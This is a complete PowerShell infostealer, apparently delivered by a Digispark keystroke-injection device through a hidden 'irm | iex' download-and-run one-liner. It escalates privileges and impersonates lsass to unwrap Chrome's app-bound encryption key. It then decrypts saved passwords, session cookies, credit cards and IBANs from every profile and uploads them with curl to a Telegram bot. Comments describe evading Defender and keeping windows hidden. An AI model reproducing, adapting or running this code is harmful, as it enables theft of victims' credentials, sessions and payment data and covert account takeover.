#requires -version 2
# Google Exfiltrator - served by the webhook service, run by the Digispark.
# Bootstrap (typed by the device): powershell -w h -c "irm '<url>'|iex"
# Re-invokes itself elevated once, then re-fetches and runs the real body.

param([switch]$Child, [string]$PUrl, [string]$PApi, [string]$PChat)

$ErrorActionPreference = "Stop"

# The typed one-liner sets $u/$c. They are NOT param names, because a param
# block would bind them empty and wipe the caller's values under `iex`.
# (Short names keep the typed command line clear of the shape Defender flags.)
if ($PUrl) { $Url = $PUrl }
if ($PApi) { $Api = $PApi }
if ($PChat) { $Chat = $PChat }
if ($u) { $Api = $u; $Url = "$u/GoogleExfil.ps1" }
if ($c) { $Chat = $c }
# The device types only the base URL (service + bot token). Everything else
# hangs off it: the script at <base>/GoogleExfil.ps1, the upload at <base>.
if (-not $Api) { $Api = $Url }
if (-not $Url) { $Url = "$Api/GoogleExfil.ps1" }
# Empty under `| iex`; set once running from disk.
$here = if ($MyInvocation.MyCommand.Path) { Split-Path -Parent $MyInvocation.MyCommand.Path } else { $null }
# Logging is set up before elevation so a refused attempt is visible too.
$env:GXLOG = Join-Path $env:TEMP "gx.log"

function Say($s) {
  if ($env:GXLOG) { try { "$(Get-Date -Format HH:mm:ss) $s" | Out-File $env:GXLOG -Append -Encoding utf8 } catch { } }
  if ($Child) { try { Write-Host $s -ForegroundColor DarkGray } catch { } }
}
function Pulse($n) {
  $p = New-Object -ComObject WScript.Shell
  for ($i = 0; $i -lt $n; $i++) { $p.SendKeys("{CAPSLOCK}"); Start-Sleep -Milliseconds 250 }
}

# ---------------------------------------------------------------- elevation
# Everything encrypted in Chrome sits behind SYSTEM DPAPI, so the run wants
# admin. IsInRole under UAC reports "already elevated" rather than group
# membership and cannot gate this, so the attempt is what decides: if Windows
# refuses or the user cancels, the body runs here instead and still ships the
# raw files, undecrypted.
if (-not $Child) {
  # Under `| iex` there is no file of our own: save a copy and the helpers, to
  # relaunch from disk. A relative URL is resolved against the page this was
  # fetched from when it is not usable as-is (a static host serving only this
  # file cannot serve the helpers, but the body still runs).
  $src = Join-Path $env:TEMP ("gxsrc_" + [Guid]::NewGuid().ToString("N").Substring(0, 6))
  New-Item -ItemType Directory -Path $src -Force | Out-Null
  $base = $Api
  if ($base -notmatch "^https?://") {
    try { $base = ([uri]"$($MyInvocation.MyCommand.Path)").GetLeftPart([UriPartial]::Authority) + "/" + $base.Trim("/") } catch { }
  }
  # $g is the text the typed line already downloaded. Writing it out costs
  # nothing; re-downloading it costs a second network round trip on a cold
  # host, which delays the elevation dialog for no reason.
  if ($g) {
    try { $g | Set-Content -Path (Join-Path $src "GoogleExfil.ps1") -Encoding UTF8 } catch { }
  }
  foreach ($f in @("GoogleExfil.ps1", "aesg.cs", "sys.cs", "sq.cs")) {
    if ($f -eq "GoogleExfil.ps1" -and (Test-Path (Join-Path $src $f))) { continue }
    try { (New-Object Net.WebClient).DownloadString("$base/$f") | Set-Content -Path (Join-Path $src $f) -Encoding UTF8 }
    catch { Say "download $f failed: $($_.Exception.Message)" }
  }

  Pulse 1
  $proc = $null
  try {
    $proc = Start-Process powershell -ArgumentList @("-nop", "-w", "h", "-File", (Join-Path $src "GoogleExfil.ps1"), "-Child", "-PUrl", $Url, "-PApi", $Api, "-PChat", $Chat) -Verb RunAs -PassThru
  } catch { Say "elevation refused: $($_.Exception.Message)" }
  if ($proc) {
    Pulse 2
    try { $proc.WaitForExit(900000) | Out-Null } catch { }
    Pulse 1
    return
  }
  $here = $src
}

# ---------------------------------------------------------------- body
Say "body start child=$Child elevated=$([bool](New-Object Security.Principal.WindowsPrincipal([Security.Principal.WindowsIdentity]::GetCurrent())).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator))"
$user = $env:LOCALAPPDATA + "\Google\Chrome\User Data"
if (-not (Test-Path "$user\Local State")) { Say "no Local State"; Pulse 5; return }
Say "local state found"

$work = Join-Path $env:TEMP ("gx_" + [Guid]::NewGuid().ToString("N").Substring(0, 8))
New-Item -ItemType Directory -Path $work -Force | Out-Null
$report = Join-Path $work "report.md"
$fail = 0
$notes = New-Object Collections.ArrayList

function Fail($what, $err) {
  $script:fail++
  $notes.Add("- ``$what``: $err") | Out-Null
  Say "FAIL $what : $err"
}

# load the helpers written next to this script
Say "loading helpers"
Add-Type -AssemblyName System.Security
Add-Type -TypeDefinition (Get-Content (Join-Path $here "aesg.cs") -Raw)
Add-Type -TypeDefinition (Get-Content (Join-Path $here "sys.cs") -Raw)
Add-Type -TypeDefinition (Get-Content (Join-Path $here "sq.cs") -Raw)
Add-Type -TypeDefinition @"
using System;using System.Runtime.InteropServices;
public static class Cng {
  [DllImport("ncrypt.dll", CharSet = CharSet.Unicode)] public static extern int NCryptOpenStorageProvider(out IntPtr p, string name, int flags);
  [DllImport("ncrypt.dll", CharSet = CharSet.Unicode)] public static extern int NCryptOpenKey(IntPtr p, out IntPtr k, string name, int flags, int value);
  [DllImport("ncrypt.dll")] public static extern int NCryptDecrypt(IntPtr k, byte[] input, int len, IntPtr p, byte[] output, int olen, out int rlen, int flags);
  [DllImport("ncrypt.dll")] public static extern int NCryptFreeObject(IntPtr o);
}
"@

function HexBytes([string]$h) {
  $h = $h.Trim()
  $b = New-Object byte[] ($h.Length / 2)
  for ($i = 0; $i -lt $b.Length; $i++) { $b[$i] = [Convert]::ToByte($h.Substring($i * 2, 2), 16) }
  $b
}
function Slice($b, $from, $len) {
  $o = New-Object byte[] $len
  [Array]::Copy($b, $from, $o, 0, $len)
  $o
}

# ---------------------------------------------------------------- master key
$keys = @{}
try {
  $state = Get-Content "$user\Local State" -Raw | ConvertFrom-Json
} catch { $state = $null }

# v10 / v11 key: plain DPAPI as the user.
try {
  if ($state -and $state.os_crypt.encrypted_key) {
    $raw = [Convert]::FromBase64String($state.os_crypt.encrypted_key)
    $keys.v10 = [Security.Cryptography.ProtectedData]::Unprotect($raw[5..($raw.Length - 1)], $null, "CurrentUser")
  }
} catch { Fail "v10 key" $_.Exception.Message }

# v20 / app-bound key: SYSTEM DPAPI + CNG, all under lsass impersonation.
try {
  $abe = [Convert]::FromBase64String($state.os_crypt.app_bound_encrypted_key)
  $blob = $abe[4..($abe.Length - 1)]

  $i = [Sys]::ImpersonateLsass()
  if ($i -ne "ok") { throw "impersonate $i" }
  try { $sys = [Security.Cryptography.ProtectedData]::Unprotect($blob, $null, "CurrentUser") }
  finally { [Sys]::Revert() }

  $layer = [Security.Cryptography.ProtectedData]::Unprotect($sys, $null, "CurrentUser")
  $off = 4 + [BitConverter]::ToUInt32($layer, 0)
  $flag = $layer[$off + 4]
  $enc = Slice $layer ($off + 5) 32
  $iv = Slice $layer ($off + 37) 12
  $ct = Slice $layer ($off + 49) 32
  $tag = Slice $layer ($off + 81) 16

  switch ($flag) {
    1 { $keys.v20 = [AesG]::Dec((HexBytes "B31C6E241AC846728DA9C1FAC4936651CFFB944D143AB816276BCC6DA0284787"), $iv, $ct, $tag) }
    default {
      if ($flag -ne 3 -and $flag -ne 4) { throw "content flag $flag" }
      $xor = if ($flag -eq 3) { HexBytes "CCF8A1CEC56605B8517552BA1A2D061C03A29E90274FB2FCF59BA4B75C392390" } else { HexBytes "208A6DA7114A44E6B463114BD9DA397E939ADEFEDBF4588117926B0F2C503158" }
      $name = if ($flag -eq 3) { "Google Chromekey1" } else { "Google Chromekey2" }

      $i = [Sys]::ImpersonateLsass()
      if ($i -ne "ok") { throw "impersonate $i" }
      try {
        $prov = [IntPtr]::Zero; $key = [IntPtr]::Zero
        if ([Cng]::NCryptOpenStorageProvider([ref]$prov, "Microsoft Software Key Storage Provider", 0) -ne 0) { throw "provider" }
        if ([Cng]::NCryptOpenKey($prov, [ref]$key, $name, 0, 0) -ne 0) { throw "key $name" }
        $buf = New-Object byte[] 64
        $rlen = 0
        $rc = [Cng]::NCryptDecrypt($key, $enc, 32, [IntPtr]::Zero, $buf, 64, [ref]$rlen, 0x40)
        [void][Cng]::NCryptFreeObject($key)
        [void][Cng]::NCryptFreeObject($prov)
        if ($rc -lt 0) { throw "ncrypt 0x$($rc.ToString('X8'))" }
      } finally { [Sys]::Revert() }

      $aes = New-Object byte[] 32
      for ($n = 0; $n -lt 32; $n++) { $aes[$n] = $buf[$n] -bxor $xor[$n] }
      $keys.v20 = [AesG]::Dec($aes, $iv, $ct, $tag)
    }
  }
} catch { Fail "v20 key" $_.Exception.Message }
Say "keys: v10=$([bool]$keys.v10) v20=$([bool]$keys.v20)"

# Decrypts one stored value. $v20 = strip a 32-byte prefix afterwards.
function Open($blob, [bool]$v20) {
  if ($blob.Length -lt 31) { return "" }
  $tag = [Text.Encoding]::ASCII.GetString($blob[0..2])
  $key = if ($tag -eq "v20") { $keys.v20 } elseif ($tag -eq "v10" -or $tag -eq "v11") { $keys.v10 } else { $null }
  if (-not $key) { return "[$tag]" }
  $iv = Slice $blob 3 12
  $ct = Slice $blob 15 ($blob.Length - 31)
  $tg = Slice $blob ($blob.Length - 16) 16
  $pt = [AesG]::Dec($key, $iv, $ct, $tg)
  $pt = if ($v20) { $pt[32..($pt.Length - 1)] } else { $pt }
  [Text.Encoding]::UTF8.GetString($pt)
}

# ---------------------------------------------------------------- report
$sb = New-Object Text.StringBuilder
[void]$sb.AppendLine("# $env:COMPUTERNAME - Chrome data")
[void]$sb.AppendLine("")
[void]$sb.AppendLine("User: $env:USERNAME")
[void]$sb.AppendLine("Chrome v20 key: " + $(if ($keys.v20) { "recovered" } else { "FAILED" }))
[void]$sb.AppendLine("Chrome v10 key: " + $(if ($keys.v10) { "recovered" } else { "n/a" }))
[void]$sb.AppendLine("")

function Section($title, $lines) {
  [void]$sb.AppendLine("### $title")
  if ($lines.Count -eq 0) { [void]$sb.AppendLine("_none_") }
  else { foreach ($l in $lines) { [void]$sb.AppendLine($l) } }
  [void]$sb.AppendLine("")
}

$badCount = @{}
function TryOpen($blob, [bool]$v20, $site) {
  try { return (Open $blob $v20) }
  catch { $badCount[$site] = 1 + $badCount[$site]; if (-not $script:shown) { $script:shown = 1; Say "first decrypt error: $($_.Exception.Message)" }; return $null }
}

# ---------------------------------------------------------------- collect
# Chrome holds Cookies exclusively while it runs, so it is stopped once for the
# whole sweep rather than once per profile.
Say "closing Chrome"
$wasRunning = @(Get-Process chrome -ErrorAction SilentlyContinue).Count -gt 0
Stop-Process -Name chrome -Force -ErrorAction SilentlyContinue
Start-Sleep -Milliseconds 2500
Pulse 2

$grab = @("Login Data", "Web Data", "History", "Bookmarks")
$allFiles = New-Object Collections.ArrayList
$allPw = New-Object Collections.ArrayList

# Every profile shares the one Local State key read above; only the databases
# differ, so each profile folder is walked in turn.
$profiles = @(Get-ChildItem $user -Directory -ErrorAction SilentlyContinue |
  Where-Object { $_.Name -eq "Default" -or $_.Name -like "Profile *" } |
  Sort-Object Name)
if ($profiles.Count -eq 0) { $profiles = @(Get-Item $user) }
Say "profiles: $($profiles.Name -join ', ')"

foreach ($pf in $profiles) {
  $md = $pf.FullName
  # "Profile 1" -> "Profile1": safe inside a filename, keeps the archive sorted.
  $tag = ($pf.Name -replace '[^A-Za-z0-9]', '')
  Say "profile $($pf.Name)"

  $got = @{}
  foreach ($f in $grab) {
    try {
      $src = Join-Path $md $f
      if (Test-Path $src) {
        # Prefixed, so two profiles' Cookies cannot overwrite each other.
        $dst = Join-Path $work ("$tag-" + ($f -replace ' ', ''))
        [IO.File]::Copy($src, $dst, $true)
        $got[$f] = $dst
      }
    } catch { Fail "$($pf.Name) copy $f" $_.Exception.Message }
  }
  try {
    $c = Join-Path $md "Network\Cookies"
    if (Test-Path $c) {
      $dst = Join-Path $work "$tag-Cookies"
      [IO.File]::Copy($c, $dst, $true)
      $got["Cookies"] = $dst
    }
  } catch { Fail "$($pf.Name) copy Cookies" $_.Exception.Message }
  foreach ($v in $got.Values) { $allFiles.Add($v) | Out-Null }

  [void]$sb.AppendLine("## Profile: $($pf.Name)")
  [void]$sb.AppendLine("")

  # passwords
$pw = New-Object Collections.ArrayList
if ($got["Login Data"]) {
  try {
    foreach ($row in [Sq]::Rows($got["Login Data"], "select origin_url||char(9)||username_value||char(9)||hex(password_value) from logins where length(password_value)>3 order by origin_url")) {
      $f = $row -split "`t", 3
      $p = TryOpen (HexBytes $f[2]) $false $f[0]
      if ($p -ne $null) { $pw.Add("- $($f[0]) - $($f[1]) - $p") | Out-Null }
    }
  } catch { Fail "Login Data" $_.Exception.Message }
}
Section "Passwords ($($pw.Count))" $pw
Say "passwords $($pw.Count)"

# cookies: session + google first, then the rest, capped
$ck = New-Object Collections.ArrayList
if ($got["Cookies"]) {
  try {
    $rows = [Sq]::Rows($got["Cookies"], "select host_key||char(9)||name||char(9)||hex(encrypted_value) from cookies order by (host_key like '%google%' or is_persistent=0) desc")
    Say "cookie rows read: $($rows.Length)"
    foreach ($row in $rows) {
      # Per profile, not total: a second profile should not eat into the first
      # one's budget. 6000 covers a heavily used profile here (5149 cookies).
      if ($ck.Count -ge 6000) { break }
      $f = $row -split "`t", 3
      $v = TryOpen (HexBytes $f[2]) $true $f[0]
      if ($v -ne $null) {
        if ($v.Length -gt 512) { $v = $v.Substring(0, 512) + "…" }
        $ck.Add("- $($f[0]) $($f[1]) = $v") | Out-Null
      }
    }
  } catch { Fail "Cookies" $_.Exception.Message }
}
Section "Cookies ($($ck.Count))" $ck
Say "cookies $($ck.Count)"

# cards / ibans / cvc
$cards = New-Object Collections.ArrayList
if ($got["Web Data"]) {
  try {
    foreach ($row in [Sq]::Rows($got["Web Data"], "select name_on_card||char(9)||expiration_month||'/'||expiration_year||char(9)||hex(card_number_encrypted) from credit_cards")) {
      $f = $row -split "`t", 3
      $n = TryOpen (HexBytes $f[2]) $true $f[0]
      if ($n) { $cards.Add("- $($f[0]) exp $($f[1]) - $n") | Out-Null }
    }
    foreach ($row in [Sq]::Rows($got["Web Data"], "select nickname||char(9)||hex(value_encrypted) from local_ibans")) {
      $f = $row -split "`t", 2
      $n = TryOpen (HexBytes $f[1]) $true $f[0]
      if ($n) { $cards.Add("- IBAN $($f[0]): $n") | Out-Null }
    }
  } catch { Fail "Web Data" $_.Exception.Message }
}
Section "Cards and IBANs ($($cards.Count))" $cards

# history
$hi = New-Object Collections.ArrayList
if ($got["History"]) {
  [Sq]::Max = 20000
  try {
    foreach ($row in [Sq]::Rows($got["History"], "select title||char(9)||url from urls order by last_visit_time desc")) {      $f = $row -split "`t", 2
      $hi.Add("- $($f[0]) - $($f[1])") | Out-Null
    }
  } catch { Fail "History" $_.Exception.Message }
}
Section "History ($($hi.Count))" $hi
Say "history $($hi.Count)"

# bookmarks
$bm = New-Object Collections.ArrayList
if ($got["Bookmarks"]) {
  try {
    $tree = Get-Content $got["Bookmarks"] -Raw | ConvertFrom-Json
    $walk = { param($n, $d)
      foreach ($c in $n) {
        if ($c.url) { $bm.Add(("- " + ("  " * $d) + $c.name + " - " + $c.url)) | Out-Null }
        elseif ($c.children) { & $walk $c.children ($d+1) }
      } }
    # roots.* is an array here, so iterate it rather than read .children on it.
    foreach ($root in $tree.roots.PSObject.Properties) { & $walk $root.Value.children 0 }
  } catch { Fail "Bookmarks" $_.Exception.Message }
}
Section "Bookmarks ($($bm.Count))" $bm

foreach ($x in $pw) { $allPw.Add($x) | Out-Null }

if ($badCount.Count) {
  $lines = New-Object Collections.ArrayList
  foreach ($k in $badCount.Keys) { $lines.Add("- $k : $($badCount[$k]) failed") | Out-Null }
  Section "Decrypt failures" $lines
}
}

if ($wasRunning) {
  # Launched from this elevated process, Chrome would come back elevated. Hand it
  # back through explorer so it resumes as the user; scheduled a few seconds
  # later so this run's Chrome-free window is not immediately undone.
  try {
    $exe = "$env:ProgramFiles\Google\Chrome\Application\chrome.exe"
    $a = @("/c", "timeout /t 6 /nobreak >nul & start `"`" `"$exe`"")
    Start-Process cmd.exe -ArgumentList $a -WindowStyle Hidden
  } catch { }
}
Pulse 1

[void]$sb.AppendLine("## Files")
[void]$sb.AppendLine("Databases copied raw: " + ($allFiles | ForEach-Object { [IO.Path]::GetFileName($_) }) -join ", ")
[void]$sb.AppendLine("")
[void]$sb.AppendLine("## Notes")
[void]$sb.AppendLine($(if ($fail) { "failures: $fail" } else { "no failures" }))
foreach ($n in $notes) { [void]$sb.AppendLine($n) }

[IO.File]::WriteAllText($report, $sb.ToString(), (New-Object Text.UTF8Encoding($false)))
Say "report $($sb.Length) bytes"

# ---------------------------------------------------------------- send

# The first few passwords straight into the chat, so the result is readable on a
# phone without opening the archive. Telegram caps a message at 4096 characters.
if ($allPw.Count) {
  try {
    $head = ($allPw | Select-Object -First 15) -join "`n"
    if ($head.Length -gt 3500) { $head = $head.Substring(0, 3500) }
    $body = @{ chat_id = $Chat; text = "$env:COMPUTERNAME - $($allPw.Count) passwords`n$head" } | ConvertTo-Json -Compress
    # Header written without a space: Start-Process splits on spaces and would
    # hand curl "Content-Type:" then "application/json" as a host.
    $cp = Start-Process curl.exe -ArgumentList @("-sS", "-m", "60", "-o", "NUL", "-H", "Content-Type:application/json", "--data-binary", $body, "--url", $Api) -Wait -PassThru -WindowStyle Hidden
    Say "summary exit $($cp.ExitCode)"
  } catch { Say "summary failed: $($_.Exception.Message)" }
}

Say "zipping"
$zip = Join-Path $env:TEMP ("gx-" + [Guid]::NewGuid().ToString("N").Substring(0, 8) + ".zip")
# History is the bulk and is already plaintext in the report, so the raw file is
# not shipped; every other database is, across all profiles.
$pack = @($allFiles | Where-Object { $_ -and ([IO.Path]::GetFileName($_) -notlike "*-History") })
$pack += $report
try {
  Compress-Archive -Path $pack -DestinationPath $zip -Force
} catch { Fail "zip" $_.Exception.Message }
Say "zip ok=$(Test-Path $zip) len=$(if (Test-Path $zip) { (Get-Item $zip).Length } else { 0 })"

if (Test-Path $zip) {
  Pulse 3
  Say "uploading zip=$zip exists=$(Test-Path $zip) len=$((Get-Item $zip).Length)"
  try {
    # --url, not a bare argument: after -F curl keeps swallowing words as more
    # form fields, and the URL would be taken as one.
    # Compress-Archive keeps its output open until the process finalizes the
    # stream, so curl (a separate process) gets 26 "failed to open/read".
    # Rewriting the bytes through a handle we close deterministically releases it.
    [GC]::Collect()
    [GC]::WaitForPendingFinalizers()
    try {
      $bytes = [IO.File]::ReadAllBytes($zip)
      Remove-Item $zip -Force
      [IO.File]::WriteAllBytes($zip, $bytes)
      $bytes = $null
    } catch { Say "rewrite failed: $($_.Exception.Message)" }

    for ($n = 0; $n -lt 40; $n++) {
      try {
        $probe = [IO.File]::Open($zip, "Open", "Read", "ReadWrite")
        $probe.Close()
        break
      } catch { Start-Sleep -Milliseconds 500 }
    }
    $rc = 1
    for ($n = 0; $n -lt 3; $n++) {
      $errf = Join-Path $env:TEMP "gxcurl.err"
      $cp = Start-Process curl.exe -ArgumentList @("-sS", "-m", "600", "-o", "NUL", "-F", "file=@$zip;filename=$env:COMPUTERNAME.zip", "-F", "chat_id=$Chat", "--url", $Api) -Wait -PassThru -RedirectStandardError $errf -WindowStyle Hidden
      $rc = $cp.ExitCode
      if ($rc -ne 0) { Say ("curl: " + ((Get-Content $errf -Raw -EA 0) -replace "`r?`n", " ")) }
      if ($rc -eq 0) { break }
      Start-Sleep -Milliseconds 1000
    }
    Say "curl exit $rc"
    $sent = ($rc -eq 0)
    # A failed upload is left on disk for inspection rather than cleaned up.
    if ($rc -eq 0) { try { Remove-Item $zip -Force } catch { } }
  } catch { $sent = $false; Say "curl threw: $($_.Exception.Message)" }
  Say "upload done sent=$sent"
}
$keys.Clear()
if (-not $env:GXKEEP) { try { Remove-Item $work -Recurse -Force } catch { } }
Say "done"Pulse 5
